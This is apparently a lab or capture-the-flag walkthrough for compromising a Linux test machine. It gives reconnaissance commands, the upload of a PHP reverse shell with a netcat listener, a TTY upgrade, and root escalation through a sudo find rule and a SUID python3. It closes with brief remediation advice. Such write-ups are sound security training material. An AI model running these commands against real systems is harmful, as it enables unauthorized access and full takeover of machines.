# Linux Exploitation & Privilege Escalation Walkthrough

- **Target**: Lab Linux Machine (`10.10.10.30`)
- **Difficulty**: Easy → Medium
- **Tools Used**: `Nmap`, `Gobuster`, `Netcat`, `Python`, `GTFOBins`

---

## 1. Reconnaissance (`Nmap`)
```bash
nmap -sC -sV -p- -T4 -oN full_scan.nmap 10.10.10.30
```
Open ports found:
- `22/tcp` — OpenSSH 8.2p1
- `80/tcp` — Apache httpd 2.4.41

---

## 2. Web Enumeration & Initial Foothold
1. Run `gobuster` on port `80`:
   ```bash
   gobuster dir -u http://10.10.10.30 -w /usr/share/wordlists/dirb/common.txt -x php,txt
   ```
2. Discovered `/upload.php` allowing unauthenticated `.php` file uploads.
3. Upload a PHP reverse shell (`shell.php`), start a listener (`rlwrap nc -lvnp 4444`), and trigger `http://10.10.10.30/uploads/shell.php`.
4. Upgrade to an interactive TTY shell:
   ```bash
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   # Ctrl+Z -> stty raw -echo; fg -> export TERM=xterm
   ```

---

## 3. Privilege Escalation Enumeration
Check current user, sudo rules, and SUID binaries:
```bash
id                     # uid=33(www-data)
sudo -l                # Check if www-data can run anything via sudo
find / -perm -4000 -type f 2>/dev/null
```

### Path A: Sudo Misconfiguration
If `sudo -l` shows `(root) NOPASSWD: /usr/bin/find`:
```bash
sudo find . -exec /bin/sh -p \; -quit
```

### Path B: SUID Binary Abuse
If `/usr/bin/python3` has the SUID bit set (`-rwsr-xr-x`):
```bash
/usr/bin/python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

---

## 4. Verification & Remediation
- Run `id` → `euid=0(root)` and read `/root/root.txt`.
- **Remediation**: Restrict file upload extensions & MIME types, disable PHP execution in upload directories, remove unnecessary `NOPASSWD` sudo rules, and audit SUID binaries.
